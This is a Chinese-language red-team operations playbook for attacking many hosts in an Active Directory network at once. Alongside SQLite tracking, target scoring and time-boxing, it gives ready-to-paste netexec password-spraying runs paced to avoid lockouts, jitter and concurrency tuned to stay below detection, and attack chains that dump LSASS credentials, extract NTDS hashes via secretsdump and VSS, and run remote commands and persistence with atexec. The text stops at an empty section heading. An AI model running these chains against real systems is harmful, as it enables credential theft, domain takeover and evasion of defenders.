# ENGINEERING-OPS — 工程化与编排作战卡（多目标不失控）

本卡定位：目标数从 1 涨到 1000 时，失控点不在技术而在状态——谁被打过、打到哪一步、凭据归谁、下一秒打谁。本卡把这三件事做成可查询的库、可复算的分、可回放的日志。
本卡定位：26 节全部落成文件格式或可粘贴命令：台账是 SQLite（DDL 在第 2 节），批量是 `nxc` 集群模式，解析是 `jq` / `python3` / `nmap -oX`，编排是 bash 状态机 + marker 文件。
本卡定位：验收标准一句话——任意时刻一条 SQL 能答出"还有几个高价值目标没打、卡在哪个阶段、卡了几天、日志在哪"。

```
卡 ID : ENGINEERING-OPS        域 : post-exp-ops / engineering
覆盖 : 26 条（台账 4 / 优先级 4 / 批量 4 / 时间盒 4 / 工具链 4 / 复盘 3 / 协作 3）
依赖 : sqlite3 · nxc(netexec) · nmap/masscan · jq · python3 · ssh · tee · timeout · proxychains4
占位 : [ENG]=行动代号 [TGT]=目标IP [DOM]=AD域名 [DC]=域控 [U]=用户名 [P]=口令 [H]=NTLM
路径 : ROOT=$HOME/engagements/[ENG]，DB=$ROOT/state/eng.db
```
导航：一 台账 1–4 · 二 优先级 5–8 · 三 批量 9–12 · 四 时间盒 13–16 · 五 工具链 17–20 · 六 复盘 21–23 · 七 协作 24–26

---
# 一、资产台账
## 1. 台账字段设计

只记"会改变决策"的字段，记不住的塞 `notes`。

| 字段 | 取值域 | 写入来源 |
|---|---|---|
| `asset_key` | MAC / 机器 SID / SSH 指纹 / certfp / `hostname+os` | 归并时算（第 4 节） |
| `ip` `hostname` `fqdn` | 当前主 IP；NetBIOS 名；AD 登记的 DNS 名 | masscan·nmap / `nxc smb` / `nxc ldap`、`dig -x` |
| `ad_domain` | `CORP.LOCAL`（大写） | `nxc smb`、`bloodhound-python` |
| `os` `role` | 带版本不写"Windows"；dc/fs/web/db/jump/vpn/ws/ot/mail/ci | `nxc smb`、`nmap -O`、人工判定 |
| `net_seg` `hops` | `10.20.3.0/24`（横向分组键）；0=入口机，1=一跳 | 由 IP/拓扑算 |
| `reach` | 0–100 可达性 | 第 5 节评分表 |
| `priv_level` | 0 无 / 1 低权 / 2 普通用户 / 3 本地管理员 / 4 域管·root | 由凭据反推 |
| `data_value` `detect_noise` | 0–100 数据价值 / 检测噪声（越高越吵） | 第 5 节评分表 |
| `score` | 触发器自动算 | SQL 触发器（第 6 节） |
| `stage` | recon/foothold/privesc/lateral/objective/persist/cleanup/dead | 每次动作后更新 |
| `risk_flag` | `clean/noisy/honeypot/fragile/hold` | 人工或规则 |
| `owner` | 这台是谁打的（缩写） | 谁动谁写 |
## 2. 建表 SQL

CSV 只做导出交换，主库是 SQLite（并发读、索引、触发器、`ON CONFLICT`）。

```bash
ROOT="$HOME/engagements/[ENG]"; DB="$ROOT/state/eng.db"
mkdir -p "$ROOT"/{recon,creds,loot,logs,scripts,state,reports}
sqlite3 "$DB" <<'SQL'
PRAGMA journal_mode=WAL; PRAGMA foreign_keys=ON;
CREATE TABLE IF NOT EXISTS assets (
  asset_id INTEGER PRIMARY KEY, asset_key TEXT NOT NULL UNIQUE, ip TEXT, hostname TEXT, fqdn TEXT,
  ad_domain TEXT, os TEXT, role TEXT, net_seg TEXT, hops INTEGER DEFAULT 0, reach INTEGER DEFAULT 0,
  priv_level INTEGER DEFAULT 0, data_value INTEGER DEFAULT 0, detect_noise INTEGER DEFAULT 0, score REAL DEFAULT 0,
  stage TEXT DEFAULT 'recon', risk_flag TEXT DEFAULT 'clean', owner TEXT DEFAULT '',
  first_seen TEXT DEFAULT (datetime('now')), last_seen TEXT DEFAULT (datetime('now')), notes TEXT DEFAULT '',
  CHECK (priv_level BETWEEN 0 AND 4),
  CHECK (stage IN ('recon','foothold','privesc','lateral','objective','persist','cleanup','dead')));
CREATE INDEX IF NOT EXISTS ix_assets_score ON assets(score DESC);
CREATE INDEX IF NOT EXISTS ix_assets_stage ON assets(stage);   CREATE INDEX IF NOT EXISTS ix_assets_seg ON assets(net_seg);
CREATE TABLE IF NOT EXISTS ports (id INTEGER PRIMARY KEY, asset_id INTEGER NOT NULL REFERENCES assets(asset_id) ON DELETE CASCADE,
  port INTEGER NOT NULL, proto TEXT DEFAULT 'tcp', state TEXT DEFAULT 'open', service TEXT, product TEXT, version TEXT,
  banner TEXT, seen_at TEXT DEFAULT (datetime('now')), UNIQUE (asset_id, port, proto));
CREATE TABLE IF NOT EXISTS aliases (asset_id INTEGER NOT NULL REFERENCES assets(asset_id) ON DELETE CASCADE,
  kind TEXT NOT NULL, value TEXT NOT NULL, UNIQUE (kind, value));      -- 同一台机的多个入口/多个 IP
CREATE TABLE IF NOT EXISTS creds (id INTEGER PRIMARY KEY, domain TEXT DEFAULT '', username TEXT NOT NULL, secret TEXT NOT NULL,
  kind TEXT DEFAULT 'plain', source TEXT, asset_id INTEGER REFERENCES assets(asset_id),
  valid_on INTEGER DEFAULT 0, admin_on INTEGER DEFAULT 0, lockout_ok INTEGER DEFAULT 1, used_at TEXT, note TEXT);
CREATE UNIQUE INDEX IF NOT EXISTS ux_creds ON creds(domain, username, kind, secret);
CREATE TABLE IF NOT EXISTS actions (id INTEGER PRIMARY KEY, ts TEXT DEFAULT (datetime('now')),
  asset_id INTEGER REFERENCES assets(asset_id), phase TEXT, tool TEXT, cmd TEXT NOT NULL,
  exit INTEGER, ok INTEGER DEFAULT 1, logfile TEXT, operator TEXT DEFAULT '');   -- 每条命令一行
CREATE TABLE IF NOT EXISTS findings (id INTEGER PRIMARY KEY, asset_id INTEGER REFERENCES assets(asset_id),
  title TEXT NOT NULL, severity TEXT DEFAULT 'info', detail TEXT, path TEXT, ts TEXT DEFAULT (datetime('now')));
CREATE TABLE IF NOT EXISTS limits (kind TEXT, value TEXT, note TEXT);           -- 网段/端口/时间窗
CREATE TABLE IF NOT EXISTS stage_log (id INTEGER PRIMARY KEY, asset_id INTEGER REFERENCES assets(asset_id),
  stage TEXT NOT NULL, entered TEXT DEFAULT (datetime('now')), exited TEXT, minutes INTEGER, outcome TEXT);
SQL
sqlite3 -header -csv "$DB" "select * from assets order by score desc;" > "$ROOT/reports/assets.csv"
sqlite3 "$DB" ".mode csv" ".import --skip 1 /tmp/nmap_out.csv ports_raw"   # 外部结果回灌
```
## 3. 自动化记录：每条命令自动追加

```bash
# $ROOT/logs/runlog.sh —— source 后使用 runlog <tag> <cmd...>
runlog() {
  local tag="$1"; shift; local ts log; ts=$(date -u +%Y%m%dT%H%M%SZ)
  log="$ROOT/logs/${tag}_${ts}.log"
  printf '## %s | tag=%s | cwd=%s | cmd=%s\n' "$ts" "$tag" "$PWD" "$*" >>"$log"
  set +e; "$@" 2>&1 | tee -a "$log" "$ROOT/logs/all.log"; local rc=${PIPESTATUS[0]}; set -e
  printf '## exit=%d\n' "$rc" >>"$log"
  printf '%s\t%s\t%s\t%s\n' "$ts" "$tag" "$rc" "$log" >>"$ROOT/logs/index.tsv"; return "$rc"
}
# 工具跑完顺手落库，杜绝"跑了没记"
nxc_rec() { local proto="$1" targets="$2"; shift 2
  runlog "nxc_${proto}" nxc "$proto" "$targets" "$@" --log "$ROOT/logs/nxc_${proto}.log"; local rc=$?
  sqlite3 "$DB" "INSERT INTO actions(phase,tool,cmd,exit,ok,logfile,operator) VALUES('batch','nxc',
    'nxc $proto $targets $*',$rc,$([ $rc -eq 0 ] && echo 1 || echo 0),'$ROOT/logs/nxc_${proto}.log','${OPER:-me}');"
  return $rc; }
source "$ROOT/logs/runlog.sh"
nxc_rec smb 10.20.0.0/24 -u '[U]' -p '[P]' -t 16 --timeout 8 --jitter 2 --continue-on-success
```
## 4. 去重与合并

主键不用 IP（换网卡、NAT、双网卡会把一台机裂成两行）。`asset_key` 取第一个命中的稳定标识：

| 序 | 标识 | 采集命令 | 稳定性 |
|---|---|---|---|
| 1 | 虚拟化 UUID / 云实例 ID | `dmidecode -s system-uuid`、`curl -s 169.254.169.254/latest/meta-data/instance-id` | 重装才变 |
| 2 | Windows 机器 SID | `impacket-lookupsid '[DOM]/[U]:[P]@[TGT]'` | 加域后不变 |
| 3 | SSH 主机指纹 | `ssh-keyscan -T 3 -t ed25519,rsa [TGT] 2>/dev/null \| ssh-keygen -lf -` | 重装才变 |
| 4 | TLS 证书 sha256 | `openssl s_client -connect [TGT]:443 </dev/null 2>/dev/null \| openssl x509 -noout -fingerprint -sha256` | 续签变 |
| 5 | MAC / `hostname+os` | `ip neigh \| awk '$1=="[TGT]"'`、`nxc smb [TGT] -u '' -p ''` | 换网卡变 |

```bash
KEY=$(ssh-keyscan -T 3 -t ed25519 [TGT] 2>/dev/null | ssh-keygen -lf - | awk '{print $2}')
sqlite3 "$DB" "INSERT INTO assets(asset_key,ip,hostname,hops,reach) VALUES('$KEY','[TGT]','[HOST]',1,40)
  ON CONFLICT(asset_key) DO UPDATE SET ip=excluded.ip, last_seen=datetime('now');
  INSERT OR IGNORE INTO aliases(asset_id,kind,value) SELECT asset_id,'ip','[TGT]' FROM assets WHERE asset_key='$KEY';"
sqlite3 "$DB" "SELECT ip,COUNT(*) c FROM assets GROUP BY ip HAVING c>1; SELECT kind,value,COUNT(*) c FROM aliases GROUP BY kind,value HAVING c>1;"
```
人工确认同一台机后合并两行（子表全部改挂 + 别名保留 + 删冗余行）：

```sql
BEGIN;
INSERT OR IGNORE INTO aliases(asset_id,kind,value) SELECT :keep,kind,value FROM aliases WHERE asset_id=:drop;
INSERT OR IGNORE INTO aliases(asset_id,kind,value) VALUES (:keep,'ip',(SELECT ip FROM assets WHERE asset_id=:drop));
UPDATE ports SET asset_id=:keep WHERE asset_id=:drop; UPDATE creds SET asset_id=:keep WHERE asset_id=:drop;
UPDATE actions SET asset_id=:keep WHERE asset_id=:drop; UPDATE findings SET asset_id=:keep WHERE asset_id=:drop;
DELETE FROM assets WHERE asset_id=:drop; UPDATE assets SET notes=notes||' merged' WHERE asset_id=:keep;
COMMIT;
```
---
# 二、优先级排序
## 5. 打分模型

| 因子 | 权重 | 100 | 75 | 50 | 25 | 0 |
|---|---|---|---|---|---|---|
| `reach` 可达性 | 0.28 | 双向出网（回连/装工具/拉文件） | 可交互登录（RDP/WinRM/SSH/SMB 写） | 只能读（SMB/LDAP/HTTP 读） | 单向（只回 DNS/ICMP） | 探测不通 |
| `priv` 权限价值 | 0.32 | 域管/云 admin/root（=4） | 本地管理员/SYSTEM/sudo（=3） | 普通域用户（=2） | 低权服务账号（=1） | 无凭据（=0） |
| `data` 数据价值 | 0.30 | NTDS/KMS/生产主库/源码主干 | 财务、客户库、OA 后台 | 业务数据、共享盘 | 空机、测试机、纯跳板 | 蜜罐/无数据 |
| `noise` 检测噪声 | 0.10 反向 | EDR+NDR+蜜罐+值守 | 有 SIEM 无行为检测 | 只有系统日志 | 无人看 | 裸机 |
## 6. 加权公式与示例

```
raw   = 0.28·reach + 0.32·(priv_level×25) + 0.30·data + 0.10·(100−noise)
score = raw × (1 − 0.04·min(hops,6))        # 每多一跳落地成本 +4%，6 跳封顶 −24%
```

| 目标 | role | reach | priv | data | noise | hops | raw | score |
|---|---|---|---|---|---|---|---|---|
| `10.20.3.14` | 文件服务器 | 75 | 75 | 50 | 25 | 2 | 21+24+15+7.5=67.5 | 62.1 |
| `10.20.0.5` | 域控 | 75 | 100 | 100 | 75 | 2 | 21+32+30+2.5=85.5 | 78.7 |
| `10.20.9.2` | 双网卡跳板 | 100 | 75 | 25 | 50 | 1 | 28+24+7.5+5=64.5 | 61.9 |

分数最高的是域控，最先动手的是跳板：执行序 = "门槛可达的最高分"，不是绝对最高分——域控的第一条命令要域凭据，跳板的第一条命令要零前提。

```sql
CREATE TRIGGER IF NOT EXISTS trg_score AFTER UPDATE OF reach,priv_level,data_value,detect_noise,hops ON assets
BEGIN
  UPDATE assets SET score = round((0.28*NEW.reach + 0.32*(NEW.priv_level*25) + 0.30*NEW.data_value
    + 0.10*(100-NEW.detect_noise)) * (1 - 0.04*MIN(NEW.hops,6)), 1) WHERE asset_id = NEW.asset_id;
END;
-- 改了权重后全量刷：UPDATE assets SET reach=reach;
```
## 7. 时间有限时的决策树

```bash
if   [ 已有域管/root 类凭据 ]                        ; then 凭据跑遍全网（验证 > 扩面）
elif [ 已控主机有双网卡/NAT/路由表指向新网段 ]        ; then 扩面（唯一能线性放大成果的动作）
elif [ 本地管理员凭据≥3 台且同口令 ]                 ; then 找复用：一次 hash 铺 full mesh
elif [ 有可交互入口（WinRM/SSH/RDP 可达且有账号）]   ; then 打点：先拿 shell 再谈价值
elif [ 有匿名可读面（SMB/LDAP 匿名、免认证 API）]    ; then 抽数据定价值，回填 data 分
else                                                 ; 回侦察：补网段、补凭据源（配置文件/仓库/GPO）
fi
```
三道硬闸，任一命中立即切动作，不再加码当前目标：

| 闸 | 触发 | 动作 |
|---|---|---|
| 时间闸 | 单目标耗时 > 总预算 15% | 冻结，`stage` 标 `stall`，换下一个 |
| 噪声闸 | 出现拦截 / 账号锁定 / 蜜罐特征 | 立刻停手，标 `honeypot` 或 `noisy`，冷却 24h |
| 价值闸 | 已拿到 ≥2 类交付级证据 | 停止扩面，转"证明 + 归档 + 复现脚本" |
## 8. 1000 IP → 10 个高价值目标

| 级 | 输入 | 动作 | 输出 | 丢弃规则 |
|---|---|---|---|---|
| S0 存活 | 1000 | `masscan -p1-65535 --rate 5000` | ~412 | 全端口无响应 |
| S1 服务 | 412 | `nmap -sT -Pn --top-ports 200 --open -oX` | ~168 | 签名强制的纯 SMB + 无 SMBv1 |
| S2 指纹 | 168 | `nxc smb/winrm/rdp/ldap` 空凭据 | ~47 | 确认打印机/IoT 且不在交付面 |
| S3 弱入口 | 47 | 匿名 share、guest、默认口令、免认证 API | ~12 | 无凭据且无可利用 CVE |
| S4 命中 | 12 | 已有凭据复放 `--continue-on-success` | ~10 | 锁定门槛高且价值低 |
| S5 定级 | 10 | 人工打分 + `role` 判定 | 10 | 打不出区分度的并入现有目标 |

```bash
sudo masscan -iL "$ROOT/recon/ranges.txt" -p1-65535 --rate 5000 -oL "$ROOT/recon/s0.txt"
awk '$1=="open"{print $4}' "$ROOT/recon/s0.txt" | sort -u > "$ROOT/recon/alive.txt"
nmap -iL "$ROOT/recon/alive.txt" -sT -Pn -n --top-ports 200 --open --min-rate 800 --max-retries 1 -oX "$ROOT/recon/s1.xml"
python3 "$ROOT/scripts/nmap2csv.py" "$ROOT/recon/s1.xml" "$ROOT/recon/s1.csv"     # 脚本见第 18 节
awk -F, 'NR>1 && $5=="open"{print $1}' "$ROOT/recon/s1.csv" | sort -u > "$ROOT/recon/hosts.txt"
nxc_rec smb   "$ROOT/recon/hosts.txt" -u '' -p ''    -t 32 --timeout 6 --no-progress
nxc_rec smb   "$ROOT/recon/hosts.txt" -u guest -p '' --shares -t 16
sqlite3 "$DB" "select distinct username from creds where kind='plain' and lockout_ok=1;" > "$ROOT/creds/users.txt"
nxc_rec smb   "$ROOT/recon/hosts.txt" -u "$ROOT/creds/users.txt" -p '[P]' --continue-on-success -t 8 --jitter 3
```
---
# 三、批量执行
## 9. `nxc` 批量模式

```bash
nxc smb 10.20.0.0/24 -u '[U]' -p '[P]' -t 32 --timeout 8 --jitter 2 --no-progress \
    --continue-on-success --log "$ROOT/logs/smb_batch.log" --json
nxc smb "$ROOT/recon/hosts.txt" -u '[U]' -H '[H]' -t 4 --pass-pol     # 喷洒前先读锁定策略
# 开关: -t 并发(默认256，内网稳定16–32) / --timeout 慢链路8–12 / --jitter S 每连接随机1..S秒 / --continue-on-success 喷洒必带(否则首胜即停) / --no-bruteforce 按行配对不交叉 / --local-auth / -M 模块 / --no-progress
```
`nxc` 不自带重跑，用日志反向生成待重试清单：

```bash
for i in 1 2 3; do [ -s "$ROOT/recon/todo.txt" ] || break
  nxc smb "$ROOT/recon/todo.txt" -u "$ROOT/creds/users.txt" -p '[P]' -t 8 --timeout 10 --jitter 3 \
      --continue-on-success --log "$ROOT/logs/retry_$i.log" --json
  grep -oP '^SMB\s+\K[0-9.]+' "$ROOT/logs/retry_$i.log" | sort -u > "$ROOT/recon/done_$i.txt"
  comm -23 "$ROOT/recon/todo.txt" "$ROOT/recon/done_$i.txt" > "$ROOT/recon/n.txt"; mv "$ROOT/recon/n.txt" "$ROOT/recon/todo.txt"
  sleep 60
done
```
## 10. 并发控制与速率公式

```
RTT_eff = RTT_avg + jitter/2;   RPS ≈ T / RTT_eff;   conn/s ≈ T / 单连接全周期
上限约束: conn/s ≤ C_target  ⇒  T ≤ C_target × 单连接全周期
```

| 目标类型 | C_target（conn/s） | T 档（RTT 2ms 内网） | jitter |
|---|---|---|---|
| Windows SMB（域内服务器） | 5 | 8–16 | 2 |
| 域控 LDAP/Kerberos | 8 | 8 | 2 |
| WinRM / RDP | 4 | 4–8 | 2 |
| 边界设备管理口（VPN/FW） | 2 | 2–4 | 3 |
| 老旧设备 / PLC / HMI | 1 | 1（串行） | 5 |

实算：RTT 2ms、SMB 登录全周期 300ms、T=16 → `conn/s = 16/0.3 ≈ 53`，是 `C_target=5` 的 10 倍——铺面用 `nmap`，认证动作压到 `-t 8 --jitter 2`（有效 3–5 conn/s）。

```
每账号可尝试次数 = 锁定阈值 − 1
喷洒间隔(s)      = 锁定窗口(s) × (阈值 − 1) / 每账号每轮尝试数
# 阈值 5 / 窗口 30min / 每轮 1 次 → 间隔 = 1800×4/1 = 7200s，同账号 2 小时一轮
```
## 11. 分布式执行：多跳板分工

按网段切片，每台跳板一个 slice、一个 `HOME`、一份日志；主控只做合并。

```bash
python3 - <<'PY'
import ipaddress
hosts=[str(h) for n in open('recon/ranges.txt').read().split() for h in ipaddress.ip_network(n).hosts()]
N=4
for i in range(N): open(f'recon/shard_{i}.txt','w').write('\n'.join(hosts[i::N]))
PY
for i in 0 1 2 3; do ssh -o BatchMode=yes node$i "mkdir -p /eng/home && cd /eng && HOME=/eng/home \
  nohup nxc smb shard_$i.txt -u '[U]' -p '[P]' -t 16 --jitter 2 --continue-on-success \
  --log /eng/logs/smb_$i.log --json >/dev/null 2>&1 &"; done
for i in 0 1 2 3; do scp node$i:/eng/logs/smb_$i.log "$ROOT/logs/"; done
cat "$ROOT"/logs/smb_*.log | grep -oP '^SMB\s+\K[0-9.]+' | sort -u | wc -l
```
切片用 `hosts[i::N]` 交错分：整段 /24 不压到同一条链路（同段设备往往共用一台交换机与一个检测点）。
## 12. 幂等性

| 类别 | 例子 | 重跑后果 | 处理 |
|---|---|---|---|
| 天然幂等（读） | `nxc --shares`、`nmap`、`ldapsearch` | 无 | 随便重跑 |
| 幂等写（收敛） | `INSERT … ON CONFLICT`、`mkdir -p`、`touch marker` | 无 | 重跑 |
| 非幂等（有痕） | 建账号、装持久化、投利用、改配置 | 痕迹翻倍、目标异常 | 必须 `once` 包裹 |

```bash
set -Eeuo pipefail; trap 'echo "FAIL line=$LINENO cmd=$BASH_COMMAND rc=$?" >&2' ERR
once() { local k="$1"; shift; local f="$ROOT/state/$k.done"
  [ -f "$f" ] && { echo "[skip] $k done at $(cat "$f")"; return 0; }
  "$@" && { date -u +%FT%TZ > "$f"; echo "[done] $k"; }; }
once exploit_10.20.3.14_pwn nxc smb 10.20.3.14 -u '[U]' -p '[P]' -x 'whoami'
once persist_10.20.3.14_svc impacket-atexec '[DOM]/[U]:[P]@10.20.3.14' 'cmd /c ...'
```
---
# 四、时间盒与阶段管理
## 13. 阶段划分与预算

10 工作日（80 人时）基线：

| 阶段 | 预算 | 人时 | 交付物 | 退出判据 |
|---|---|---|---|---|
| 侦察 | 12% | 10h | `assets` ≥N 行、`ports` 有指纹 | 连续 2h 无新资产 |
| 立足 | 20% | 16h | 1 个可交互 shell + 1 个有效凭据 | 能连跑 3 条命令 |
| 提权 | 14% | 11h | `priv_level=3` ≥3 台 | 本地管理员≥3 或域管≥1 |
| 横向 | 24% | 19h | 跨 ≥2 个网段 | 新网段有可交互落点 |
| 目标 | 20% | 16h | 交付级证据（文件/截图/hash 清单） | 证据可离线复现 |
| 驻留·清场 | 5%+5% | 各 4h | ≥1 条重启存活通道 / 清场清单全勾 | 重连 1 次 + 30 项无空项 |

缩放：`阶段人时 = 总人时 × 百分比`，`总人时 = 人数 × 天数 × 8 × 0.7`（0.7 是开会与沟通损耗）。
## 14. 时间盒纪律

```bash
timeout 1800 bash -c 'nxc smb [TGT] -u "[U]" -p "[P]" -M lsassy -t 4' || echo "[timebox] 30min 无结果 -> stall"
sqlite3 -header -column "$DB" "SELECT stage,COUNT(*) n,
  ROUND(AVG(julianday('now')-julianday(last_seen))*24,1) hours_idle FROM assets GROUP BY stage ORDER BY n DESC;"
```
1. 单目标单元：利用链 30 分钟、信息收集 90 分钟；超时无条件落记录转下一个。
2. 同一技术 2 次不成功即换技术，不换目标（换目标丢情报，换技术只丢时间）。
3. 每阶段末 20% 时间做"保交付"：证据归档、复现脚本落地，剩余时间才继续扩面。
## 15. 进度同步模板

```markdown
## [ENG] 状态 @ 2026-11-22T14:00Z  操作员: [name]  阶段: 横向（第 3/10 天）
打穿: 14/47（objective 3 / lateral 5 / foothold 6）  凭据: 27 组（域用户 21 / 本地管理员 5 / 域管 1，已验证 19）
网段: 10.20.0.0/24 全通 / 10.20.3.0/24 半通 / 10.30.0.0/16 未进
卡点: 10.20.3.14 提权失败 3 次（SeImpersonate 无土豆可用，mimikatz 被拦）
下一步: ①换 printspooler 路径 ②并行推 10.20.9.2 双网段 ③今晚归档已有证据
告警: 10.20.3.14 触发 1 次 Defender 告警，已停手冷却
```
```bash
sqlite3 -header -column "$DB" "SELECT stage,COUNT(*) n FROM assets GROUP BY stage;
SELECT 'creds',COUNT(*) total,SUM(valid_on>0) verified,SUM(admin_on>0) admin FROM creds;
SELECT ip,hostname,score,stage,ROUND((julianday('now')-julianday(last_seen))*24) hours_stale
FROM assets WHERE stage NOT IN ('dead','objective') ORDER BY score DESC LIMIT 5;"
```
## 16. 交付节点倒排

`阶段最晚开始 = 交付日 − Σ(本阶段及之后所有阶段人时)/日产能`

```bash
python3 - <<'PY'
from datetime import date, timedelta
d0=date(2026,12,5); cap=8*0.7*2                          # 2 人 × 8h × 0.7
ph=[("侦察",12),("立足",20),("提权",14),("横向",24),("目标",20),("驻留",5),("清场",5)]
tot=sum(p for _,p in ph); cur=d0
for name,pct in reversed(ph):
    cur -= timedelta(days=tot*pct/100/cap); print(f"{name:4s} 最晚开始 {cur} 预算 {tot*pct/100/cap:.1f} 天")
PY
# 侦察 最晚开始 2026-11-27 预算 1.4 天 / 立足 2026-11-29 预算 2.3 天 / ...
```
三条硬规则：清场时间不可压缩（它是交付物的一部分）；反推出的起点已过期时砍横向预算而非目标预算；任一阶段超预算 20% 立即重跑倒排并把新表贴进状态模板。

---
# 五、工具链与自动化
## 17. 三条流水线

```bash
# 侦察链：网段 -> assets 行
masscan -iL ranges.txt -p1-65535 --rate 5000 -oL s0.txt && awk '$1=="open"{print $4}' s0.txt | sort -u > alive.txt \
 && nmap -iL alive.txt -sT -Pn -n --top-ports 200 --open -oX s1.xml \
 && python3 scripts/nmap2csv.py s1.xml s1.csv \
 && nxc smb "$(awk -F, 'NR>1{print $1}' s1.csv | sort -u)" -u '' -p '' -t 32 --no-progress --log smb.log \
 && bloodhound-python -d [DOM] -u '[U]' -p '[P]' -ns [DC] -c All --zip
# 立足链：有效凭据 -> shell
nxc smb targets.txt -u users.txt -p '[P]' --pass-pol --continue-on-success -t 8 --jitter 3 --log spray.log \
 && nxc smb targets.txt -u '[U]' -p '[P]' --shares --sessions --loggedon-users -M spider_plus -o DOWNLOAD_FLAG=True \
 && nxc winrm [TGT] -u '[U]' -p '[P]' -x 'whoami /priv'
# 横向链：本地管理员 -> 域控
nxc smb [TGT] -u '[U]' -p '[P]' -M lsassy \
 && impacket-secretsdump '[DOM]/[U]:[P]@[TGT]' -just-dc-ntlm -outputfile loot/ntds_[DOM] \
 && nxc smb [DC] -u '[U]' -H '[H]' --ntds vss -t 4
```
## 18. 结果解析

`nxc --json` 的字段先枚举再写解析（版本间字段差异大，写死必踩空）：

```bash
ls -t ~/.nxc/logs/*.nxc | head -1 | jq -c 'keys'     # ["group","host","hostname","ip","port","service","timestamp"]
jq -r '[.ip,.hostname,(.port|tostring),.service] | @csv' ~/.nxc/logs/*.nxc | sort -u > nxc_all.csv   # 全量入表
jq -r 'select(.group=="smb") | .ip' ~/.nxc/logs/*.nxc | sort -u > smb_hosts.txt   # 单协议回灌
```
```python
# scripts/nmap2csv.py — nmap -oX 转 CSV，纯 stdlib
import xml.etree.ElementTree as ET, csv, sys
root = ET.parse(sys.argv[1]).getroot(); w = csv.writer(open(sys.argv[2], "w", newline=""))
w.writerow(["ip","hostname","port","proto","state","service","product","version","cpe","script"])
for h in root.findall("host"):
    st = h.find("status")
    if st is None or st.get("state") != "up": continue
    ip = [a.get("addr") for a in h.findall("address") if a.get("addrtype") in ("ipv4","ipv6")][0]
    hn_el = h.find("hostnames/hostname"); hn = hn_el.get("name") if hn_el is not None else ""
    for p in h.findall("ports/port"):
        sv = p.find("service") if p.find("service") is not None else ET.Element("service")
        w.writerow([ip, hn, p.get("portid"), p.get("protocol"), p.find("state").get("state"), sv.get("name",""),
                    sv.get("product",""), sv.get("version",""), "|".join(c.get("name","") for c in sv.findall("cpe")),
                    ";".join(f'{s.get("id")}={s.get("output","")[:80]}' for s in p.findall("script"))])
```

| 工具 | 结构化开关 | 解析 |
|---|---|---|
| `nmap` | `-oX out.xml`（另存 `-oA` 保三格式） | 上面脚本 / `nmap -oG` + awk |
| `nxc` | `--json --log f.log` | `jq` |
| `masscan` | `-oL list.txt` | `awk '$1=="open"{print $4":"$3}'` |
## 19. 一键复现

```bash
#!/usr/bin/env bash
# repro/foothold_[TGT].sh — 复现 10.20.3.14 的立足路径
# 前置: 能路由到 [TGT]; 有 creds 表里的 [DOM]/[U]:[P]; 445 开放
set -Eeuo pipefail
TGT="${1:?usage: $0 <target>}"; DRY="${DRY:-1}"
step() { echo "== $*"; [ "$DRY" = "1" ] && { echo "   (dry-run)"; return 0; }; "$@"; }
step nxc smb "$TGT" -u '[U]' -p '[P]' --shares
step nxc smb "$TGT" -u '[U]' -p '[P]' -x 'whoami /all'
step nxc smb "$TGT" -u '[U]' -p '[P]' -M spider_plus -o DOWNLOAD_FLAG=True
echo "判据: 'Pwn3d!' 且 whoami 返回 nt authority\\system 或 [DOM]\\[U]"
```
配套 `repro/README.md` 四段：前置状态、命令序列（编号）、成功判据（可 grep 的字符串）、残留与清理（文件/账号/服务名）。
## 20. 环境隔离

一个行动一个根目录、一个 `HOME`、一份代理配置，不共用：

```bash
ROOT="$HOME/engagements/[ENG]"; mkdir -p "$ROOT"/{recon,creds,loot,logs,scripts,state}
export HOME="$ROOT/home" ALL_PROXY="socks5://127.0.0.1:1080" HTTP_PROXY="$ALL_PROXY" HTTPS_PROXY="$ALL_PROXY"   # nxc 的 ~/.nxc 随 HOME 走
proxychains4 -f "$ROOT/scripts/proxychains_eng.conf" nxc smb [TGT] -u '[U]' -p '[P]'
ssh -F "$ROOT/scripts/ssh_config_eng" -o UserKnownHostsFile="$ROOT/state/known_hosts" node0
nxc ldap [DC] -u '[U]' -p '[P]' --dns-server [DC]      # 内网名解析走目标 DNS，不污染本机
export TZ=UTC                                          # 统一 UTC，倒排才不差 8 小时
```
隔离五件套：`HOME`（`~/.nxc` 凭据库）/ `ALL_PROXY`+`proxychains -f`（出网路径）/ `--dns-server`（内网解析）/ `-o UserKnownHostsFile`（主机指纹）/ `TZ=UTC`（时间基准）——任一项串用，台账与交付物一起被污染。

---
# 六、复盘
## 21. 复盘模板

```markdown
## [ENG] 复盘 · 第 N 次行动 (2026-11-22, 操作员 a/b/c)
### 时间线（actions 表直出）
sqlite3 -header -column state/eng.db "select ts,phase,tool,substr(cmd,1,60),exit from actions order by id;"
### 数字（一条命令落数）
目标面 472 存活 / 47 有服务 / 10 高价值；动作 138 条，失败 21（15%）
成果 shell 6 / 本地管理员 5 / 域管 1 / 交付级证据 3 类
用时 侦察 11h / 立足 18h / 提权 15h / 横向 15h（横向超预算 20%）
### 做对了什么（写触发条件，可复制）
1. 先 --pass-pol 再喷洒 → 0 锁定      2. 双网卡跳板优先于高价值主机 → 一次拿 2 个网段
### 做错了什么（写当时依据，不用形容词）
1. 死磕 4h（预算 90min），依据"见 SeImpersonate 就以为必成"   2. 台账 2h 未更新，同机被打两次
### 下次改什么（带负责人与截止日）
- [ ] 时间盒加 timeout 硬闸（a, 12-01）    - [ ] 每 2h 落一次 status 快照（b, 12-01）
```
## 22. 失败归类

| 类型 | 判别问题 | 典型证据 | 对策 |
|---|---|---|---|
| 技术失败 | 命令/工具/版本/网络的问题？ | `actions.exit!=0`、`timeout`、`connection refused` | 修脚本、补依赖、加超时重试 |
| 判断失败 | 依据错、选错路、该切没切？ | 事后看台账，当时有反向信号未采信 | 改决策树与打分权重，写回卡片 |
| 运气 | 目标重启、蓝屏、恰逢打补丁、防守方换人？ | 日志里目标侧无异常响应，仅时间点不巧 | 记录，不改流程 |

判断失败占比 > 40% 时，问题在方法论不在工具：下一轮先改决策树再动手。
## 23. 知识沉淀

新手法写回 `domains/post-exp-ops/<子域>/<CARD>.md`，固定六段：

```markdown
## <序号>. <手法名>（<平台> / <前置权限>）
**场景**：一句话说清什么时候用（触发条件，不写"渗透测试中"）。
**前置**：权限/凭据/网络位置/工具版本。
**命令**：可直接粘贴的块，占位符就地标注。
**判据**：成功时输出里出现什么（可 grep 的字符串）。
**失败模式**：报错文本 → 原因 → 下一步。
**检测面**：留下什么日志/事件 ID/文件。
```
索引行：| ENGINEERING-OPS | post-exp-ops/engineering/ENGINEERING-OPS.md | 26 节 | 台账/优先级/批量/时间盒/复盘/协作 |
---
# 七、团队协作
## 24. 分工模式

